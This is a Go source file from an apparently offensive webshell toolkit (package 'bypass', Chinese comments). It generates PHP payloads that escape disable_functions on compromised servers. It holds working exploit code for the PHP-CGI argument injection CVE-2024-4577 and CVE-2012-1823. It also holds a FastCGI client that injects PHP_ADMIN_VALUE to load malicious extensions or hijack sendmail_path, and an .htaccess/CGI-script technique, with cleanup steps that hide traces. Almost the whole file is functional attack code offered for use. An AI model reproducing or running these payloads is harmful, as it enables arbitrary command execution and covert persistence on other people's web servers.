package bypass

import (
	"crypto/sha256"
	"encoding/hex"
	"net/url"
	"path"
	"strings"
)

// cve20244577Payload 利用 CVE-2024-4577：Windows PHP-CGI 会把 %AD 按系统代码页
// best-fit 映射成 '-'，于是查询串里的 %ADd 变成 -d，可注入 allow_url_include /
// auto_prepend_file=php://input / disable_functions=，POST body 即被当 PHP 执行。
// 先试 CVE-2024-4577 的 %AD 形式，再试 CVE-2012-1823 的原始 "?-d" 形式。
func cve20244577Payload() string {
	return "$__b='ASPARTAME_CVE4577_'.'B';$__e='ASPARTAME_CVE4577_'.'E';" +
		"if(!__asp_f('fsockopen')||!__asp_f('fwrite')||!__asp_f('fread')||!__asp_f('feof')||!__asp_f('fclose')){echo 'NO_CVE4577';}else{" +
		"if(__asp_f('stream_context_set_default')){@stream_context_set_default(array('ssl'=>array('verify_peer'=>false,'verify_peer_name'=>false)));}" +
		"$__hosts=array();$__sa=isset($_SERVER['SERVER_ADDR'])?trim($_SERVER['SERVER_ADDR']):'';" +
		"if($__sa!==''&&$__sa!=='0.0.0.0'){$__hosts[]=$__sa;}$__hosts[]='127.0.0.1';" +
		"$__port=isset($_SERVER['SERVER_PORT'])?(int)$_SERVER['SERVER_PORT']:80;" +
		"$__ssl=(!empty($_SERVER['HTTPS'])&&strtolower($_SERVER['HTTPS'])!=='off');" +
		"$__path=isset($_SERVER['SCRIPT_NAME'])?$_SERVER['SCRIPT_NAME']:'';" +
		"if($__path===''){$__path=isset($_SERVER['PHP_SELF'])?$_SERVER['PHP_SELF']:'/';}" +
		"$__host=isset($_SERVER['HTTP_HOST'])?$_SERVER['HTTP_HOST']:(isset($_SERVER['SERVER_NAME'])?$_SERVER['SERVER_NAME']:'localhost');" +
		"$__c64=@base64_encode('{ '.$c.' ; } 2>&1');" +
		"$__php='<?php echo \"ASPARTAME_CVE4577_\".\"B\";@system(base64_decode(\"'.$__c64.'\"));echo \"ASPARTAME_CVE4577_\".\"E\";?>';" +
		"$__qs=array('?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input+%ADd+disable_functions%3d'," +
		"'?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input+-d+disable_functions%3d');" +
		"$__resp=null;" +
		"foreach($__hosts as $__h){foreach($__qs as $__q){if($__resp!==null){break;}" +
		"$__fp=@fsockopen(($__ssl?'ssl://':'').$__h,$__port,$__en,$__es,3);" +
		"if(!$__fp){continue;}" +
		"$__req='POST '.$__path.$__q.\" HTTP/1.0\\r\\nHost: \".$__host.\"\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: \".strlen($__php).\"\\r\\nConnection: close\\r\\n\\r\\n\".$__php;" +
		"if(@fwrite($__fp,$__req)===false){@fclose($__fp);continue;}" +
		"$__r='';while(!@feof($__fp)){$__r.=@fread($__fp,8192);}@fclose($__fp);" +
		"if(strpos($__r,$__b)!==false&&strpos($__r,$__e)!==false){$__resp=$__r;}" +
		"}}" +
		"if($__resp===null){echo 'NO_CVE4577';}else{" +
		"$__p1=strpos($__resp,$__b);$__p2=strpos($__resp,$__e,$__p1+strlen($__b));" +
		"if($__p1===false||$__p2===false){echo 'NO_CVE4577';}else{echo substr($__resp,$__p1+strlen($__b),$__p2-$__p1-strlen($__b));}}" +
		"}"
}

// fpmExtPayload 通过 FastCGI 的 PHP_ADMIN_VALUE 加载用户上传的 PHP 扩展（FuckFastCGI）：
// 扩展需与目标 PHP ABI 匹配并导出 hello_world()（参数交给 system 并输出）。
// 请求经 auto_prepend_file=php://input 执行一段 PHP，把命令交给 hello_world()。
func fpmExtPayload(extPath string) string {
	extPath = strings.TrimSpace(extPath)
	if extPath == "" {
		return "echo 'NO_EXT';"
	}
	tpl := fcgiClientPHP + `
$ext=base64_decode('__EXT64__');
if($ext===''){echo 'NO_EXT';}elseif(!__asp_f('urlencode')||!__asp_f('dirname')||!__asp_f('basename')){echo 'NO_FPMEXT';}else{
$d=@dirname($ext);$n=@basename($ext);
$__q=@urlencode($c);
$code='<?php echo "ASPARTAME_FPMEXT_"."B";hello_world($_GET["command"]);echo "ASPARTAME_FPMEXT_"."E";?>';
$P=array(
'GATEWAY_INTERFACE'=>'FastCGI/1.0',
'REQUEST_METHOD'=>'GET',
'SERVER_SOFTWARE'=>'nginx',
'REMOTE_ADDR'=>'127.0.0.1',
'REMOTE_PORT'=>'12345',
'SERVER_ADDR'=>'127.0.0.1',
'SERVER_PORT'=>'80',
'SERVER_NAME'=>'localhost',
'SERVER_PROTOCOL'=>'HTTP/1.1',
'SCRIPT_FILENAME'=>__FILE__,
'SCRIPT_NAME'=>isset($_SERVER['SCRIPT_NAME'])?$_SERVER['SCRIPT_NAME']:'/index.php',
'DOCUMENT_ROOT'=>isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:(defined('__DIR__')?__DIR__:dirname(__FILE__)),
'QUERY_STRING'=>'command='.$__q,
'REQUEST_URI'=>(isset($_SERVER['SCRIPT_NAME'])?$_SERVER['SCRIPT_NAME']:'/index.php').'?command='.$__q,
'CONTENT_LENGTH'=>(string)strlen($code),
'PHP_VALUE'=>"allow_url_include = On\nopen_basedir = /\nauto_prepend_file = php://input",
'PHP_ADMIN_VALUE'=>"extension_dir = ".$d."\nextension = ".$n);
$addrs=array(
'127.0.0.1:9000','127.0.0.1:9001',
'unix:///usr/local/var/run/php-fpm.sock','unix:///usr/local/var/run/php-fpm/www.sock',
'unix:///usr/local/var/run/php-cgi-74.sock','unix:///var/run/php-fpm-www.sock',
'unix:///var/run/php-fpm.sock','unix:///var/run/php-fpm/www.sock','unix:///var/run/php/php7.4-fpm.sock',
'unix:///var/run/php/php7.2-fpm.sock','unix:///var/run/php/php5.6-fpm.sock','unix:///var/run/php5-fpm.sock',
'unix:///var/run/php/php-fpm.sock','unix:///var/run/php-fpm/php-fpm.sock',
'unix:///run/php-fpm.sock','unix:///run/php-fpm/www.sock','unix:///run/php-fpm/php-fpm.sock',
'unix:///run/php/php8.3-fpm.sock',
'unix:///run/php/php8.2-fpm.sock','unix:///run/php/php8.1-fpm.sock','unix:///run/php/php8.0-fpm.sock',
'unix:///run/php/php7.4-fpm.sock','unix:///run/php/php7.3-fpm.sock','unix:///run/php/php7.2-fpm.sock',
'unix:///run/php/php7.1-fpm.sock','unix:///run/php/php7.0-fpm.sock','unix:///run/php/php-fpm.sock',
'unix:///dev/shm/php-fpm.sock','unix:///tmp/php-fpm.sock','unix:///tmp/php5-fpm.sock');
$resp=false;
foreach($addrs as $a){
  if(strpos($a,'unix://')===0){$h=substr($a,7);$pt=-1;}
  else{$pos=strrpos($a,':');$h=substr($a,0,$pos);$pt=(int)substr($a,$pos+1);}
  $cl=new A_FCGI();
  $r=$cl->req($h,$pt,$P,$code);
  if($r!==false){$resp=$r;break;}
}
if($resp===false){echo 'NO_FPMEXT';}else{
$b='ASPARTAME_FPMEXT_'.'B';$e='ASPARTAME_FPMEXT_'.'E';
$p1=strpos($resp,$b);
if($p1===false){echo 'NO_FPMEXT_EXT';}else{
$p2=strpos($resp,$e,$p1+strlen($b));
if($p2===false){echo 'NO_FPMEXT_EXT';}else{echo substr($resp,$p1+strlen($b),$p2-$p1-strlen($b));}
}}
}`
	return strings.ReplaceAll(tpl, "__EXT64__", b64(extPath))
}

// ModCgiScriptName 由卡片/脚本地址派生稳定的随机脚本名：
// 同一卡片重复执行不会在目标目录堆文件，名字也不暴露用途。
func ModCgiScriptName(seed string) string {
	sum := sha256.Sum256([]byte(seed))
	return ".a" + hex.EncodeToString(sum[:6]) + ".ant"
}

// ModCgiScriptURL 由卡片 URL 推导 CGI 脚本的绝对地址（与当前 shell 同目录）。
func ModCgiScriptURL(rawURL, name string) string {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || u.Scheme == "" || u.Host == "" {
		return ""
	}
	dir := path.Dir(u.Path)
	if dir == "." {
		dir = "/"
	}
	u.Path = path.Join(dir, name)
	u.RawQuery = ""
	u.Fragment = ""
	return u.String()
}

// modCgiPayload 写 .htaccess + CGI 脚本，再经 HTTP 请求脚本取回命令输出。
// 命令被写入脚本（而非参数），因此不依赖 putenv，也不受 PHP disable_functions 影响。
// scriptURL 非空时直接用卡片地址推导的绝对 URL，否则按 REQUEST_URI 兜底。
// 脚本会先输出成功标记：既能识别「CGI 没执行、返回了源码/错误页」，也兼容空输出命令。
//
// 执行完（无论成败）都会删掉本次写入的脚本，并且只回滚本次追加的 .htaccess 行：
// 目标原有的 .htaccess 内容原样保留；仅当整份 .htaccess 恰好等于工具写入块
// （旧版本留下的、没有其它配置的残留）时才删除，避免在站点目录留下临时文件。
func modCgiPayload(scriptName, scriptURL string) string {
	nameB64 := b64(scriptName)
	urlCode := ""
	if strings.TrimSpace(scriptURL) != "" {
		urlCode = "$u=base64_decode('" + b64(scriptURL) + "');"
	} else {
		urlCode = "$req=isset($_SERVER['REQUEST_URI'])?$_SERVER['REQUEST_URI']:'';" +
			"$pth=@parse_url($req,PHP_URL_PATH);$pth=$pth?$pth:'';" +
			"$hs=(!empty($_SERVER['HTTPS'])&&strtolower($_SERVER['HTTPS'])!=='off');" +
			"$sch=$hs?'https':'http';" +
			"$host=isset($_SERVER['HTTP_HOST'])?$_SERVER['HTTP_HOST']:'';" +
			"$base=(substr($pth,-1)==='/')?rtrim($pth,'/'):rtrim(str_replace(chr(92),'/',dirname($pth)),'/');" +
			"$u=$sch.'://'.$host.$base.'/'.$n;"
	}
	// 标记拆成两段拼接，避免「服务器回显脚本源码」时误把源码当成执行成功。
	script := `$sc="#!/bin/sh\necho \"Content-Type: text/plain\"\necho\necho \"ASPARTAME_CGI\"\"_OK\"\n".$c." 2>&1\n";`
	// allow_url_fopen=Off 时 file_get_contents 取不到 URL，用 fsockopen 手工发 HTTP/1.0 请求。
	httpFallback := `if($out===false&&__asp_f('fsockopen')&&__asp_f('fwrite')&&__asp_f('fread')&&__asp_f('feof')&&__asp_f('fclose')&&__asp_f('parse_url')){` +
		`$p=@parse_url($u);if($p&&!empty($p['host'])){` +
		`$ssl=(isset($p['scheme'])&&strtolower($p['scheme'])==='https');` +
		`$port=isset($p['port'])?$p['port']:($ssl?443:80);` +
		`$pa=isset($p['path'])?$p['path']:'/';if(isset($p['query'])){$pa.='?'.$p['query'];}` +
		`$hp=$p['host'].((($ssl&&$port==443)||(!$ssl&&$port==80))?'':':'.$port);` +
		`$fp=@fsockopen(($ssl?'ssl://':'').$p['host'],$port,$en,$es,3);if($fp){` +
		`$req="GET ".$pa." HTTP/1.0\r\nHost: ".$hp."\r\nConnection: close\r\n\r\n";` +
		`@fwrite($fp,$req);$out='';while(!@feof($fp)){$out.=@fread($fp,8192);}@fclose($fp);` +
		`$sp=strpos($out,"\r\n\r\n");if($sp!==false){$out=substr($out,$sp+4);}}}}`
	// .htaccess 只追加这两行；$blk 同时用于回滚时比对，确保只撤销本次写入。
	htBlock := `"\nOptions +ExecCGI\nAddHandler cgi-script .ant\n"`
	return "if(!__asp_f('fopen')&&!__asp_f('file_put_contents')){echo 'NO_FILE';}else{" +
		"$d=defined('__DIR__')?__DIR__:@dirname(__FILE__);" +
		"$n=base64_decode('" + nameB64 + "');" +
		"$h=$d.'/.htaccess';" +
		phpReadFile("$h", "$ht") +
		// 原文件是否存在：file_exists 不可用时按“存在”处理，宁可留下空文件也不误删。
		"$had=__asp_f('file_exists')?@file_exists($h):true;" +
		// 读不到但文件存在（权限/读函数受限）时不要覆盖原 .htaccess，避免破坏站点配置。
		// file_exists 也不可用时无法判断是否已有文件，按“存在”处理，宁可不写也不误覆盖。
		"if($ht===false){if(__asp_f('file_exists')){$ht=@file_exists($h)?null:'';}else{$ht=null;}}" +
		"$blk=" + htBlock + ";" +
		"$add=false;" +
		"if($ht!==null&&strpos($ht,'AddHandler cgi-script .ant')===false){" +
		phpWriteFile("$h", "$ht.$blk") +
		"$add=true;}" +
		// 旧版本可能只留下工具写入的这一段（没有其它配置）：整份内容等于该块时才视为残留。
		"$legacy=($ht!==null&&trim($ht)===trim($blk));" +
		script +
		"$f=$d.'/'.$n;" +
		phpWriteFile("$f", "$sc") +
		"if(__asp_f('chmod')){@chmod($f,0777);}" +
		urlCode +
		"$out=__asp_f('file_get_contents')?@file_get_contents($u):false;" +
		httpFallback +
		"$bad=($out===false||$out===''||strpos($out,'#!/bin/sh')!==false);" +
		"if(!$bad&&strpos($out,'" + modCgiOKMarker + "')===false){$bad=true;}" +
		// 清理：内容仍是本次写入的脚本才删；.htaccess 仍是「原文+本次追加块」才回滚。
		phpReadFile("$f", "$cur") +
		"if($cur!==false&&$cur===$sc){if(__asp_f('unlink')){@unlink($f);}else{" +
		phpWriteFile("$f", "''") +
		"}}" +
		"if($add){" +
		phpReadFile("$h", "$hc") +
		"if($hc!==false&&$hc===$ht.$blk){" +
		"if(!$had&&__asp_f('unlink')){@unlink($h);}else{" +
		phpWriteFile("$h", "$ht") +
		"}}}" +
		"elseif($legacy){" +
		phpReadFile("$h", "$hc") +
		"if($hc!==false&&$hc===$ht){" +
		"if(__asp_f('unlink')){@unlink($h);}else{" +
		phpWriteFile("$h", "''") +
		"}}}" +
		"if($bad){echo 'NO_CGI';}else{" +
		"$p=strpos($out,'" + modCgiOKMarker + "');" +
		"echo substr($out,$p+strlen('" + modCgiOKMarker + "'));}" +
		"}"
}

// fpmPayload 经本地 FastCGI 重新执行当前 shell，并在请求级覆盖 sendmail_path；
// FPM 子进程再触发 error_log 时就会执行 <sendmail_path>，命令输出写入临时文件带回。
// 不需要 putenv / .so，只在 PHP-FPM 目标上有效。
//
// 标记文件 $m 在命令执行前由 sendmail_path touch，用来区分「命令本身没有输出」和
// 「触发失败」；输出用 phpReadFile 读取，file_get_contents 被禁时退回 fopen/fread。
// fcgiClientPHP 是 fpmPayload / fpmExtPayload 共用的最小 FastCGI 客户端。
const fcgiClientPHP = `class A_FCGI {
  var $s;
  function pkt($t,$c,$id){$l=strlen($c);return chr(1).chr($t).chr(($id>>8)&255).chr($id&255).chr(($l>>8)&255).chr($l&255).chr(0).chr(0).$c;}
  function nv($k,$v){
    $kl=strlen($k);$vl=strlen($v);
    $ks=($kl<128)?chr($kl):chr(($kl>>24)|128).chr(($kl>>16)&255).chr(($kl>>8)&255).chr($kl&255);
    $vs=($vl<128)?chr($vl):chr(($vl>>24)|128).chr(($vl>>16)&255).chr(($vl>>8)&255).chr($vl&255);
    return $ks.$vs.$k.$v;
  }
  function req($h,$port,$p,$b){
    if(!__asp_f('fsockopen')){return false;}
    $this->s=@fsockopen($h,$port,$en,$es,2);
    if(!$this->s){return false;}
    $id=1;$r=$this->pkt(1,chr(0).chr(1).chr(0).str_repeat(chr(0),5),$id);
    $x='';
    foreach($p as $k=>$v){$x.=$this->nv($k,$v);}
    $r.=$this->pkt(4,$x,$id).$this->pkt(4,'',$id).$this->pkt(5,$b,$id).$this->pkt(5,'',$id);
    if(@fwrite($this->s,$r)===false){@fclose($this->s);return false;}
    @fflush($this->s);
    $o='';
    while(!@feof($this->s)){
      $h=@fread($this->s,8);
      if(strlen($h)<8){break;}
      $a2=@unpack('Cver/Ctype/nid/nlen/Cpad/Cres',$h);
      $c='';
      if($a2['len']>0){$c=@fread($this->s,$a2['len']);}
      if($a2['pad']>0){@fread($this->s,$a2['pad']);}
      if($a2['type']==6||$a2['type']==7){$o.=$c;}
      if($a2['type']==3){break;}
    }
    @fclose($this->s);
    return $o;
  }
}
`

func fpmPayload(password string) string {
	trig := phpGuard() +
		"if(__asp_f('error_log')){@error_log('a',1,'a@b.c');}" +
		"if(__asp_f('mail')){@mail('a@b.c','a','a');}" +
		"if(__asp_f('mb_send_mail')){@mb_send_mail('a@b.c','a','a');}" +
		"if(__asp_f('imap_mail')){@imap_mail('a@b.c','a','a');}"
	// 注意：目标常把 stream_socket_client 列入 disable_functions（PHP<8 调用即 Fatal，
	// 整个 payload 直接消失），所以这里只用 fsockopen，并且先过黑名单。
	tpl := fcgiClientPHP + `
$code=base64_decode('__TRIG64__');
$pw=base64_decode('__PW64__');
$d=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';` +
		phpTempPath("$d", "$o") + `
$pid=__asp_f('getmypid')?@getmypid():'0';
$rnd=__asp_f('uniqid')?@uniqid():'0';
$m=$d.'/aspartame_fpm_'.$pid.$rnd.'.ok';
if($o===false){echo 'NO_TEMP';}else{
$cmd64=base64_encode($c);
$sp='/bin/sh -c "touch '.$m.' && echo '.$cmd64.'|base64 -d|sh > '.$o.' 2>&1"';
$body='ant='.urlencode($code).'&aspartame='.urlencode($code).'&pass='.urlencode($code).'&password='.urlencode($code);
if($pw!==''){$body.='&'.urlencode($pw).'='.urlencode($code);}
$P=array(
'GATEWAY_INTERFACE'=>'FastCGI/1.0',
'REQUEST_METHOD'=>'POST',
'SERVER_SOFTWARE'=>'nginx',
'REMOTE_ADDR'=>'127.0.0.1',
'REMOTE_PORT'=>'12345',
'SERVER_ADDR'=>'127.0.0.1',
'SERVER_PORT'=>'80',
'SERVER_NAME'=>'localhost',
'SERVER_PROTOCOL'=>'HTTP/1.1',
'SCRIPT_FILENAME'=>__FILE__,
'SCRIPT_NAME'=>isset($_SERVER['SCRIPT_NAME'])?$_SERVER['SCRIPT_NAME']:'/index.php',
'DOCUMENT_ROOT'=>isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:(defined('__DIR__')?__DIR__:dirname(__FILE__)),
'REQUEST_URI'=>isset($_SERVER['REQUEST_URI'])?$_SERVER['REQUEST_URI']:'/',
'CONTENT_TYPE'=>'application/x-www-form-urlencoded',
'CONTENT_LENGTH'=>(string)strlen($body),
'PHP_ADMIN_VALUE'=>'sendmail_path='.$sp);
$addrs=array(
'127.0.0.1:9000','127.0.0.1:9001',
'unix:///usr/local/var/run/php-fpm.sock','unix:///usr/local/var/run/php-fpm/www.sock',
'unix:///usr/local/var/run/php-cgi-74.sock','unix:///var/run/php-fpm-www.sock',
'unix:///var/run/php-fpm.sock','unix:///var/run/php-fpm/www.sock','unix:///var/run/php/php7.4-fpm.sock',
'unix:///var/run/php/php7.2-fpm.sock','unix:///var/run/php/php5.6-fpm.sock','unix:///var/run/php5-fpm.sock',
'unix:///var/run/php/php-fpm.sock','unix:///var/run/php-fpm/php-fpm.sock',
'unix:///run/php-fpm.sock','unix:///run/php-fpm/www.sock','unix:///run/php-fpm/php-fpm.sock',
'unix:///run/php/php8.3-fpm.sock',
'unix:///run/php/php8.2-fpm.sock','unix:///run/php/php8.1-fpm.sock','unix:///run/php/php8.0-fpm.sock',
'unix:///run/php/php7.4-fpm.sock','unix:///run/php/php7.3-fpm.sock','unix:///run/php/php7.2-fpm.sock',
'unix:///run/php/php7.1-fpm.sock','unix:///run/php/php7.0-fpm.sock','unix:///run/php/php-fpm.sock',
'unix:///dev/shm/php-fpm.sock','unix:///tmp/php-fpm.sock','unix:///tmp/php5-fpm.sock');
foreach($addrs as $a){
  if(strpos($a,'unix://')===0){$h=substr($a,7);$pt=-1;}
  else{$pos=strrpos($a,':');$h=substr($a,0,$pos);$pt=(int)substr($a,$pos+1);}
  $cl=new A_FCGI();
  if($cl->req($h,$pt,$P,$body)!==false){break;}
}
$mk=__asp_f('file_exists')?@file_exists($m):(__asp_f('is_file')?@is_file($m):false);
if(__asp_f('unlink')){@unlink($m);}` +
		phpReadFile("$o", "$out") + `
if(__asp_f('unlink')){@unlink($o);}
if($mk){if($out===false){echo 'NO_FILE';}else{echo $out;}}
elseif($out!==false&&$out!==''){echo $out;}
else{echo 'NO_FPM';}
}`
	return strings.NewReplacer(
		"__TRIG64__", b64(trig),
		"__PW64__", b64(strings.TrimSpace(password)),
	).Replace(tpl)
}
